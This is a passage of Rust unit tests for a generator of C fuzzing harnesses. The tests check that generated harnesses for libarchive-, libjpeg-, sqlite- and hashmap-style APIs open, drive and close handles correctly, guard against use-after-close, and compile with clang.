        assert!(
            main.contains("_bhf_step1_id = "),
            "the fresh decode must remain as the other branch:\n{main}"
        );
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn open_and_close_ops_cycle_the_handle_without_use_after_close() {
        // libarchive's shape: `archive_read_new` is the constructor, but
        // `archive_read_open_memory` is ALSO an open verb and used to be filtered
        // out of the alphabet with it, so the harness could never open anything.
        // Keeping it as an op — gated on liveness — reaches close/reopen and
        // re-init-over-live-state without ever driving an ordinary op on a
        // closed handle, which would be API misuse rather than a library bug.
        let (_out_guard, out) = temp_dir("seq-cycle");
        let header_source = r#"
            typedef struct arc { void *stream; int pos; } arc;
            int arc_new(arc *a);
            int arc_open_memory(arc *a, unsigned size);
            int arc_next_header(arc *a, unsigned n);
            int arc_close(arc *a);
            int arc_free(arc *a);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let step = |name: &str, role: CStepRole| CLifecycleStep {
            name: name.to_owned(),
            params: vec![CParameter {
                name: "n".to_owned(),
                c_type: "unsigned".to_owned(),
            }],
            return_type: "int".to_owned(),
            role,
        };
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-ARC".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/arc.c"),
            target: cfunction("arc_next_header"),
            handle_type: "arc".to_owned(),
            handle_param_type: "arc *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(CLifecycleStep {
                name: "arc_new".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Open,
            }),
            op_steps: vec![
                step("arc_next_header", CStepRole::Operation),
                step("arc_open_memory", CStepRole::Open),
                step("arc_close", CStepRole::Close),
            ],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(CLifecycleStep {
                name: "arc_free".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Close,
            }),
            target_includes: vec!["arc.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/arc.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
        };
        let main = fs::read_to_string(&generate_c_sequence_harness(args).unwrap().main_c).unwrap();

        // The second open verb survived into the alphabet.
        assert!(
            main.contains("arc_open_memory(&_bhf_handle"),
            "the sibling open verb must be an op, got:\n{main}"
        );
        // Ordinary and close ops require a live handle; the open op requires a
        // closed one. Those two guards are what keep use-after-close out.
        assert!(
            main.contains("if (!_bhf_handle_live) { break; }"),
            "ordinary/close ops must be gated on liveness:\n{main}"
        );
        assert!(
            main.contains("if (_bhf_handle_live) { break; }"),
            "an open op must be gated on the handle being closed:\n{main}"
        );
        // Closing clears liveness, reopening restores it — that is the cycle.
        assert!(main.contains("_bhf_handle_live = 0;"), "{main}");
        assert!(
            main.contains("_bhf_handle_live = (_bhf_step1_result == 0);"),
            "a status-returning open revives the handle only on success:\n{main}"
        );
        // Teardown is owed only for a handle still open, or the harness
        // double-frees on its own account.
        let free_pos = main
            .find("arc_free(&_bhf_handle")
            .expect("teardown emitted");
        let guard_pos = main[..free_pos]
            .rfind("if (_bhf_handle_live) {")
            .expect("teardown must sit behind a liveness guard");
        assert!(guard_pos < free_pos);
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn generate_c_sequence_harness_emits_init_loop_and_end() {
        let (_work_guard, work) = temp_dir("emit-c-sequence");
        let header = work.join("session.h");
        let source = work.join("session.c");
        let header_source = r#"
            struct session { int seed; int total; };
            int session_init(struct session *s, int seed);
            int session_step(struct session *s, int delta);
            int session_reset(struct session *s);
            void session_end(struct session *s);
        "#;
        fs::write(&header, header_source).unwrap();
        fs::write(
            &source,
            r#"
            #include "session.h"
            int session_init(struct session *s, int seed) { s->seed = seed; return 0; }
            int session_step(struct session *s, int delta) { s->total += delta; return s->total; }
            int session_reset(struct session *s) { s->total = 0; return 0; }
            void session_end(struct session *s) { s->seed = 0; }
        "#,
        )
        .unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let out = work.join("harness");
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-CSEQ".to_owned(),
            output_dir: out,
            source_path: header.clone(),
            target: cfunction("session_step"),
            handle_type: "struct session".to_owned(),
            handle_param_type: "struct session *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(CLifecycleStep {
                name: "session_init".to_owned(),
                params: vec![CParameter {
                    name: "seed".to_owned(),
                    c_type: "int".to_owned(),
                }],
                return_type: "int".to_owned(),
                role: CStepRole::Operation,
            }),
            op_steps: vec![
                CLifecycleStep {
                    name: "session_step".to_owned(),
                    params: vec![CParameter {
                        name: "delta".to_owned(),
                        c_type: "int".to_owned(),
                    }],
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
                CLifecycleStep {
                    name: "session_reset".to_owned(),
                    params: Vec::new(),
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
            ],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(CLifecycleStep {
                name: "session_end".to_owned(),
                params: Vec::new(),
                return_type: "void".to_owned(),
                role: CStepRole::Operation,
            }),
            target_includes: vec!["session.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: vec![source],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: vec![defs],
        };

        let result = generate_c_sequence_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("struct session _bhf_handle"));
        assert!(main.contains("memset(&_bhf_handle, 0, sizeof _bhf_handle)"));
        assert!(main.contains("int _bhf_init_result = session_init(&_bhf_handle, _bhf_init_seed)"));
        // The op PROGRAM comes from the fixed-stride control region at the end
        // of the input, never from the forward argument cursor — otherwise a
        // length-changing edit to an argument re-frames every later operation.
        assert!(main.contains("size_t _bhf_lifecycle_count = bhf_ctrl_step_count(Data, Size, 8)"));
        assert!(main.contains("if (Size < 41) { _bhf_lifecycle_count = 1; }"));
        assert!(main.contains("switch ((int)bhf_ctrl_op(Data, Size, _bhf_lifecycle_index, 8, 2))"));
        assert!(
            main.contains("bhf_cursor Cur = bhf_open_data(Data, Size, 41)"),
            "the argument cursor must be clamped away from the control region:\n{main}"
        );
        assert!(main.contains("session_step(&_bhf_handle"));
        assert!(main.contains("session_reset(&_bhf_handle)"));
        assert!(main.contains("session_end(&_bhf_handle)"));

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping generated C sequence harness compile: clang not on PATH");
            return;
        }
        let obj = work.join("sequence_main.o");
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed\nstdout:\n{}\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    #[test]
    fn returning_opaque_handle_sequence_constructs_drives_and_destroys_values() {
        let (_work_guard, work) = temp_dir("emit-c-returning-sequence");
        let header = work.join("parser.h");
        let header_source = r#"
            typedef struct parser_impl *parser_t;
            parser_t parser_create(const char *encoding);
            int parser_parse(parser_t p, const char *data, size_t size);
            parser_t parser_child(parser_t p, const char *context);
            void parser_free(parser_t p);
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-CRETSEQ".to_owned(),
            output_dir: work.join("harness"),
            source_path: header.clone(),
            target: cfunction("parser_parse"),
            handle_type: "parser_t".to_owned(),
            handle_param_type: "parser_t".to_owned(),
            init_returns_handle: true,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(CLifecycleStep {
                name: "parser_create".to_owned(),
                params: vec![CParameter {
                    name: "encoding".to_owned(),
                    c_type: "const char *".to_owned(),
                }],
                return_type: "parser_t".to_owned(),
                role: CStepRole::Open,
            }),
            op_steps: vec![
                CLifecycleStep {
                    name: "parser_parse".to_owned(),
                    params: vec![
                        CParameter {
                            name: "data".to_owned(),
                            c_type: "const char *".to_owned(),
                        },
                        CParameter {
                            name: "size".to_owned(),
                            c_type: "size_t".to_owned(),
                        },
                    ],
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
                CLifecycleStep {
                    name: "parser_child".to_owned(),
                    params: vec![CParameter {
                        name: "context".to_owned(),
                        c_type: "const char *".to_owned(),
                    }],
                    return_type: "parser_t".to_owned(),
                    role: CStepRole::Operation,
                },
            ],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(CLifecycleStep {
                name: "parser_free".to_owned(),
                params: Vec::new(),
                return_type: "void".to_owned(),
                role: CStepRole::Close,
            }),
            target_includes: vec!["parser.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime.clone(),
            type_defs: vec![defs],
        };

        let result = generate_c_sequence_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("parser_t _bhf_handle = parser_create(NULL);"),
            "{main}"
        );
        assert!(main.contains("if (_bhf_handle) {"), "{main}");
        assert!(!main.contains("memset(&_bhf_handle"), "{main}");
        assert!(main.contains("parser_parse(((_bhf_derived_live"), "{main}");
        assert!(main.contains("parser_free(_bhf_derived)"), "{main}");
        assert!(main.contains("parser_free(_bhf_handle)"), "{main}");
        assert!(!main.contains("parser_free(&_bhf_handle)"), "{main}");

        if Command::new("clang").arg("--version").output().is_ok() {
            let output = Command::new("clang")
                .arg("-std=c99")
                .arg("-I")
                .arg(&work)
                .arg("-I")
                .arg(runtime)
                .arg("-c")
                .arg(&result.main_c)
                .arg("-o")
                .arg(work.join("returning-sequence.o"))
                .output()
                .expect("spawn clang");
            assert!(
                output.status.success(),
                "clang failed:\n{}\n{main}",
                String::from_utf8_lossy(&output.stderr)
            );
        }
    }

    #[test]
    fn out_parameter_handle_sequence_opens_drives_and_closes_pointer_value() {
        let (_work_guard, work) = temp_dir("emit-c-out-handle-sequence");
        let header = work.join("db.h");
        let header_source = r#"
            #include <stddef.h>
            typedef struct db db;
            int db_open(const char *filename, db **out);
            int db_exec(db *handle, const char *sql, size_t size);
            int db_close(db *handle);
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-COUTSEQ".to_owned(),
            output_dir: work.join("harness"),
            source_path: header.clone(),
            target: cfunction("db_exec"),
            handle_type: "db *".to_owned(),
            handle_param_type: "db *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: Some(1),
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(CLifecycleStep {
                name: "db_open".to_owned(),
                params: vec![
                    CParameter {
                        name: "filename".to_owned(),
                        c_type: "const char *".to_owned(),
                    },
                    CParameter {
                        name: "out".to_owned(),
                        c_type: "db **".to_owned(),
                    },
                ],
                return_type: "int".to_owned(),
                role: CStepRole::Open,
            }),
            op_steps: vec![CLifecycleStep {
                name: "db_exec".to_owned(),
                params: vec![
                    CParameter {
                        name: "sql".to_owned(),
                        c_type: "const char *".to_owned(),
                    },
                    CParameter {
                        name: "size".to_owned(),
                        c_type: "size_t".to_owned(),
                    },
                ],
                return_type: "int".to_owned(),
                role: CStepRole::Operation,
            }],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(CLifecycleStep {
                name: "db_close".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Close,
            }),
            target_includes: vec!["db.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime.clone(),
            type_defs: vec![defs],
        };

        let result = generate_c_sequence_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("db * _bhf_handle = NULL;"), "{main}");
        assert!(
            main.contains("db_open(\":memory:\", &_bhf_handle)"),
            "{main}"
        );
        assert!(main.contains("db_exec(_bhf_handle"), "{main}");
        assert!(main.contains("db_close(_bhf_handle)"), "{main}");
        assert!(!main.contains("db_close(&_bhf_handle)"), "{main}");

        if Command::new("clang").arg("--version").output().is_ok() {
            let output = Command::new("clang")
                .arg("-std=c99")
                .arg("-I")
                .arg(&work)
                .arg("-I")
                .arg(runtime)
                .arg("-c")
                .arg(&result.main_c)
                .arg("-o")
                .arg(work.join("out-handle-sequence.o"))
                .output()
                .expect("spawn clang");
            assert!(
                output.status.success(),
                "clang failed:\n{}\n{main}",
                String::from_utf8_lossy(&output.stderr)
            );
        }
    }

    #[test]
    fn jpeg_header_reader_uses_public_error_and_scanline_protocol() {
        let (_work_guard, work) = temp_dir("emit-c-jpeg-sequence");
        let header = work.join("jpeglib.h");
        let header_source = r#"
            #include <stddef.h>
            typedef int boolean;
            typedef unsigned int JDIMENSION;
            typedef unsigned char JSAMPLE;
            typedef JSAMPLE *JSAMPROW;
            typedef JSAMPROW *JSAMPARRAY;
            struct jpeg_error_mgr;
            struct jpeg_common_struct { struct jpeg_error_mgr *err; };
            typedef struct jpeg_common_struct *j_common_ptr;
            struct jpeg_memory_mgr {
              JSAMPARRAY (*alloc_sarray)(j_common_ptr, int, JDIMENSION, JDIMENSION);
            };
            struct jpeg_decompress_struct {
              struct jpeg_error_mgr *err;
              JDIMENSION output_width;
              int output_components;
              JDIMENSION output_scanline;
              JDIMENSION output_height;
              struct jpeg_memory_mgr *mem;
            };
            typedef struct jpeg_decompress_struct *j_decompress_ptr;
            struct jpeg_error_mgr { void (*error_exit)(j_common_ptr); };
            struct jpeg_error_mgr *jpeg_std_error(struct jpeg_error_mgr *);
            void jpeg_CreateDecompress(j_decompress_ptr, int, size_t);
            void jpeg_destroy_decompress(j_decompress_ptr);
            void jpeg_mem_src(j_decompress_ptr, const unsigned char *, unsigned long);
            int jpeg_read_header(j_decompress_ptr, boolean);
            boolean jpeg_start_decompress(j_decompress_ptr);
            JDIMENSION jpeg_read_scanlines(j_decompress_ptr, JSAMPARRAY, JDIMENSION);
            boolean jpeg_finish_decompress(j_decompress_ptr);
            #define TRUE 1
            #define JPEG_HEADER_OK 1
            #define JPOOL_IMAGE 1
            #define JPEG_LIB_VERSION 80
            #define jpeg_create_decompress(cinfo) \
              jpeg_CreateDecompress((cinfo), JPEG_LIB_VERSION, sizeof(struct jpeg_decompress_struct))
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-CJPEGSEQ".to_owned(),
            output_dir: work.join("harness"),
            source_path: header.clone(),
            target: CFunction {
                name: "jpeg_read_header".to_owned(),
                line: 1,
                return_type: "int".to_owned(),
                params: vec![
                    c_parser::CParamDescriptor {
                        name: "cinfo".to_owned(),
                        c_type: "j_decompress_ptr".to_owned(),
                    },
                    c_parser::CParamDescriptor {
                        name: "require_image".to_owned(),
                        c_type: "boolean".to_owned(),
                    },
                ],
                ..Default::default()
            },
            handle_type: "struct jpeg_decompress_struct".to_owned(),
            handle_param_type: "j_decompress_ptr".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: None,
            op_steps: vec![CLifecycleStep {
                name: "jpeg_read_header".to_owned(),
                params: vec![CParameter {
                    name: "require_image".to_owned(),
                    c_type: "boolean".to_owned(),
                }],
                return_type: "int".to_owned(),
                role: CStepRole::Operation,
            }],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: None,
            // Auto initially sees private implementation headers too. The exact
            // public recipe must discard those and retain only jpeglib.h.
            target_includes: vec!["jpeglib.h".to_owned(), "jdmaster.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime.clone(),
            type_defs: vec![defs],
        };

        let result = generate_c_sequence_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("_bhf_error.pub.error_exit = _bhf_jpeg_error_exit"),
            "{main}"
        );
        assert!(
            main.contains("jpeg_create_decompress(&_bhf_cinfo)"),
            "{main}"
        );
        assert!(main.contains("jpeg_mem_src(&_bhf_cinfo, Data"), "{main}");
        assert!(
            main.contains("jpeg_read_header(&_bhf_cinfo, TRUE)"),
            "{main}"
        );
        assert!(main.contains("jpeg_read_scanlines(&_bhf_cinfo"), "{main}");
        assert!(
            main.contains("jpeg_destroy_decompress(&_bhf_cinfo)"),
            "{main}"
        );
        assert!(!main.contains("struct jpeg_decomp_master"), "{main}");
        assert!(!main.contains("#include \"jdmaster.h\""), "{main}");

        if Command::new("clang").arg("--version").output().is_ok() {
            let output = Command::new("clang")
                .arg("-std=c99")
                .arg("-I")
                .arg(&work)
                .arg("-I")
                .arg(runtime)
                .arg("-c")
                .arg(&result.main_c)
                .arg("-o")
                .arg(work.join("jpeg-sequence.o"))
                .output()
                .expect("spawn clang");
            assert!(
                output.status.success(),
                "clang failed:\n{}\n{main}",
                String::from_utf8_lossy(&output.stderr)
            );
        }
    }

    #[test]
    fn sqlite_prepare_uses_nul_terminated_multi_statement_vm_protocol() {
        let (_work_guard, work) = temp_dir("emit-c-sqlite-sequence");
        // The canonical repository target is declared through sqliteInt.h;
        // installed consumers use sqlite3.h. Exercise the source-tree spelling
        // that the real auto-harness selection sees.
        let header = work.join("sqliteInt.h");
        let header_source = r#"
            typedef struct sqlite3 sqlite3;
            typedef struct sqlite3_stmt sqlite3_stmt;
            #define SQLITE_OK 0
            #define SQLITE_ROW 100
            int sqlite3_open(const char *, sqlite3 **);
            int sqlite3_prepare_v2(sqlite3 *, const char *, int, sqlite3_stmt **, const char **);
            int sqlite3_step(sqlite3_stmt *);
            int sqlite3_finalize(sqlite3_stmt *);
            int sqlite3_close(sqlite3 *);
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-CSQLITESEQ".to_owned(),
            output_dir: work.join("harness"),
            source_path: header.clone(),
            target: CFunction {
                name: "sqlite3_prepare_v2".to_owned(),
                line: 1,
                return_type: "int".to_owned(),
                params: vec![
                    c_parser::CParamDescriptor {
                        name: "db".to_owned(),
                        c_type: "sqlite3 *".to_owned(),
                    },
                    c_parser::CParamDescriptor {
                        name: "sql".to_owned(),
                        c_type: "const char *".to_owned(),
                    },
                    c_parser::CParamDescriptor {
                        name: "bytes".to_owned(),
                        c_type: "int".to_owned(),
                    },
                    c_parser::CParamDescriptor {
                        name: "stmt".to_owned(),
                        c_type: "sqlite3_stmt **".to_owned(),
                    },
                    c_parser::CParamDescriptor {
                        name: "tail".to_owned(),
                        c_type: "const char **".to_owned(),
                    },
                ],
                ..Default::default()
            },
            handle_type: "sqlite3 *".to_owned(),
            handle_param_type: "sqlite3 *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: Some(1),
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: None,
            op_steps: vec![CLifecycleStep {
                name: "sqlite3_prepare_v2".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Operation,
            }],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: None,
            target_includes: vec!["sqliteInt.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime.clone(),
            type_defs: vec![defs],
        };

        let result = generate_c_sequence_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("_bhf_sql[Size] = '\\0'"), "{main}");
        assert!(
            main.contains("sqlite3_open(\":memory:\", &_bhf_db)"),
            "{main}"
        );
        assert!(main.contains("sqlite3_prepare_v2("), "{main}");
        assert!(main.contains("sqlite3_step(_bhf_stmt)"), "{main}");
        assert!(main.contains("sqlite3_finalize(_bhf_stmt)"), "{main}");
        assert!(main.contains("sqlite3_close(_bhf_db)"), "{main}");
        assert!(!main.contains("bhf_open_data"), "{main}");

        if Command::new("clang").arg("--version").output().is_ok() {
            let output = Command::new("clang")
                .arg("-std=c99")
                .arg("-I")
                .arg(&work)
                .arg("-I")
                .arg(runtime)
                .arg("-c")
                .arg(&result.main_c)
                .arg("-o")
                .arg(work.join("sqlite-sequence.o"))
                .output()
                .expect("spawn clang");
            assert!(
                output.status.success(),
                "clang failed:\n{}\n{main}",
                String::from_utf8_lossy(&output.stderr)
            );
        }
    }

    #[test]
    fn generate_c_sequence_harness_skips_incomplete_handle() {
        // GAP #6 (tidwall/hashmap.c): the sequence handle `struct hashmap` is only
        // FORWARD-declared in the harness's headers — its body is in hashmap.c, which
        // the harness does not include. Stack-allocating `struct hashmap _bhf_handle;`
        // is an illegal incomplete-type declaration, so the sequence harness must be
        // SKIPPED (UnsupportedParamType) rather than emit code that fails the build.
        let (_work_guard, work) = temp_dir("emit-c-sequence-incomplete");
        let header = work.join("map.h");
        let header_source = r#"
            struct hashmap;
            const void *hashmap_set_with_hash(struct hashmap *m, const void *item, unsigned long hash);
            void hashmap_clear(struct hashmap *m, int update_cap);
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-CSEQI".to_owned(),
            output_dir: work.join("harness"),
            source_path: header.clone(),
            target: cfunction("hashmap_set_with_hash"),
            handle_type: "struct hashmap".to_owned(),
            handle_param_type: "struct hashmap *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: None,
            op_steps: vec![CLifecycleStep {
                name: "hashmap_clear".to_owned(),
                params: vec![CParameter {
                    name: "update_cap".to_owned(),
                    c_type: "int".to_owned(),
                }],
                return_type: "void".to_owned(),
                role: CStepRole::Operation,
            }],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: None,
            target_includes: vec!["map.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: vec![defs],
        };

        let err = generate_c_sequence_harness(args).unwrap_err();
        match err {
            HarnessGenError::UnsupportedParamType(reason) => assert!(
                reason.contains("incomplete in the harness"),
                "skip reason should name the incomplete-type cause: {reason}"
            ),
            other => panic!("expected UnsupportedParamType skip, got {other:?}"),
        }
    }

    #[test]
    fn generate_c_sequence_harness_skips_unsupported_secondary_ops() {
        let (_work_guard, work) = temp_dir("emit-c-sequence-skip-op");
        let header = work.join("session.h");
        let header_source = r#"
            struct session { int seed; int total; };
            int session_step(struct session *s, int delta);
            int session_find(struct session *s, struct hidden_state *hidden);
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let out = work.join("harness");
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-CSEQ-SKIP".to_owned(),
            output_dir: out,
            source_path: header.clone(),
            target: cfunction("session_step"),
            handle_type: "struct session".to_owned(),
            handle_param_type: "struct session *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: None,
            op_steps: vec![
                CLifecycleStep {
                    name: "session_step".to_owned(),
                    params: vec![CParameter {
                        name: "delta".to_owned(),
                        c_type: "int".to_owned(),
                    }],
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
                CLifecycleStep {
                    name: "session_find".to_owned(),
                    params: vec![CParameter {
                        name: "hidden".to_owned(),
                        c_type: "struct hidden_state *".to_owned(),
                    }],
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
            ],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: None,
            target_includes: vec!["session.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: vec![defs],
        };

        let result = generate_c_sequence_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("session_step(&_bhf_handle"));
        assert!(
            !main.contains("session_find"),
            "unsupported secondary op should be skipped:\n{main}"
        );
        assert!(main.contains("switch ((int)bhf_ctrl_op(Data, Size, _bhf_lifecycle_index, 8, 1))"));
    }
}
